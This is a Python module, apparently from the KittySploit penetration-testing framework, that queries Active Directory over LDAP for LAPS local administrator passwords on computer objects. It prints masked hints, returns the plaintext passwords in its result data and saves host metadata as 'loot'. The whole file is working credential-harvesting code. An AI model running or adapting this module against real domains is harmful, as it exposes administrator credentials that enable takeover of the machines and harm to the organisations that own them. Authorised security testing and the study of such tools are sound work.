#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Read Microsoft LAPS passwords from computer objects (ldap3)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.ldap.ldap_post_client import LdapPostClient


class Module(Post, LdapPostClient):
    __info__ = {
        "name": "LDAP LAPS Password Gather",
        "description": (
            "Enumerate ms-Mcs-AdmPwd / ms-Mcs-AdmPwdPassword on computer objects "
            "when the bind principal has LAPS read rights."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.LDAP,
        "tags": ["ad", "ldap", "laps", "credentials"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["credentials"],
        },
    }

    include_legacy_attr = OptBool(True, "Also query ms-Mcs-AdmPwd (legacy)", False)
    max_hosts = OptInteger(200, "Maximum computer rows", False)
    save_loot = OptBool(True, "Write CSV to output/loot/", False)

    def run(self):
        self.get_ldap_connection()
        attrs = [
            "sAMAccountName",
            "dNSHostName",
            "ms-Mcs-AdmPwdPassword",
            "ms-Mcs-AdmPwd",
            "ms-Mcs-AdmPwdExpirationTime",
        ]
        filt = "(|(ms-Mcs-AdmPwdPassword=*)(ms-Mcs-AdmPwd=*))"
        rows = self.search(filt, attrs, size_limit=int(self.max_hosts or 200))

        findings = []
        print_info("=" * 80)
        print_status(f"LAPS-readable computers: {len(rows)}")
        for entry in rows:
            name = self.attr_str(entry, "sAMAccountName") or self.attr_str(entry, "dNSHostName")
            pwd = self.attr_str(entry, "ms-Mcs-AdmPwdPassword")
            legacy = self.attr_str(entry, "ms-Mcs-AdmPwd") if self.include_legacy_attr else ""
            exp = self.attr_str(entry, "ms-Mcs-AdmPwdExpirationTime")
            if not pwd and not legacy:
                continue
            value = pwd or legacy
            findings.append(
                {
                    "host": name,
                    "password": value,
                    "expires": exp,
                    "legacy_attr": bool(legacy and not pwd),
                }
            )
            hint = value[:2] + "…" + value[-2:] if len(value) > 6 else "…"
            print_success(f"  {name} LAPS={hint} exp={exp}")

        if not findings:
            print_warning("No LAPS passwords visible to this principal")
        elif self.save_loot:
            lines = ["host,expires,legacy"] + [
                f"{f['host']},{f['expires']},{f['legacy_attr']}" for f in findings
            ]
            relpath = "loot/laps_passwords.csv"
            if self.write_out_dir(relpath, "\n".join(lines) + "\n", quiet=True):
                print_success(f"Metadata saved to {self.output_dir_path(relpath)} (passwords omitted from CSV)")

        return self.module_result(success=True, data={"laps": findings})